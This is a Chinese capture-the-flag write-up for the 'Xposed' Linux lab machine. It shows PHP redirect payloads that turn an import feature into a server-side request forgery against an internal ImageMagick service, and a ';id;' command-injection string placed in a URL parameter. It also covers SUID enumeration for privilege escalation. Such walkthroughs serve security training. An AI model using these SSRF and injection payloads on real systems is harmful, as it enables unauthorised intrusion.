靶机：Xposed
作者：Sublarge
靶机ID: 754
系统：Linux
难度 Medium

# user
先namp扫描一下，发现80和22是开这的
直接访问80端口
随便注册一个账户登录上去
在status界面中能够看见一个9911端口
![[Pasted image 20261123193142.png]]
发现一个import界面，功能是能够访问界面
发现访问本地不能访问，但是能够访问自己的靶机
那就通过自己的靶机302重定向到9911端口，看一下返回的值
```php
<?php
header("Location: http://127.0.0.1:9911", true, 302);
?>
```
注意一下，这个不知道为什么要在发包的时候在post编码中不要url编码，不然会报错，应该是靶场问题
然后能够看到一个docker配置
```json
{
  "service": "xposed-darkroom",
  "version": "1.4.2",
  "bind": "127.0.0.1:9911",
  "endpoints": {
    "/render": "GET ?src=<filesystem-path>&caption=<text>&w=<pixels>",
    "/health": "GET"
  },
  "staging": "/var/lib/xposed/staging"
}
```
更改一下配置，改成
```php
<?php
header("Location: http://127.0.0.1:9911/render?src=/etc/passwd&caption=a&w=1", true, 302);
?>
```
重新发送服务，显示出来是
```json
{
  "ok": false,
  "job_id": "6165a79bd65e42e7b6648bbeb65888a4",
  "returncode": 1,
  "stdout": "",
  "stderr": "magick: no decode delegate for this image format `/etc/passwd' @ error/constitute.c/ReadImage/739.\n",
  "elapsed": 0.2
}
```
deepseek查出来`@ error/constitute.c/ReadImage/739.\n`是**ImageMagick**的报错
尝试直接传输一个`‘`测试一下什么报错
```json
{
  "ok": false,
  "job_id": "7617886dba76419696eda4078d1beb49",
  "returncode": 2,
  "stdout": "",
  "stderr": "/bin/sh: line 0: syntax error: unterminated quoted string\n",
  "elapsed": 0.0
}
```
回显显示/bin/sh的报错
怀疑后台是通过拼接shell来进行命令的传输的
通过`;`进行分割尝试拼接其他命令
```php
<?php
header("Location: http://127.0.0.1:9911/render?src=/etc/passwd&caption=';id;'&w=1", true, 302);
?>
```
成功，说明是通过shell执行的命令，那么就可以直接反弹shell
url编码后上传，反弹成功
成功获取user权限

# root
输入命令查看suid权限
```bash
find / -perm -u=s -type f 2>/dev/null
/bin/umount
/bin/bbsuid
/bin/mount
/usr/local/bin/xposed-hook
/usr/bin/expiry
/usr/bin/chsh
/usr/bin/chage
/usr/bin/passwd
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/chfn
/usr/sbin/suexec
```
发现异常程序，/usr/local/bin/xposed-hook
这个是一个栈溢出，我就不手搓了，找别人吧
但是上传下载的命令要熟悉一下
- **上传**：`scp 本地文件 user@靶机IP:/远程/路径/`
- **下载**：`scp user@靶机IP:/远程/文件 /本地/路径/`
需要更换成publisher来进行下载
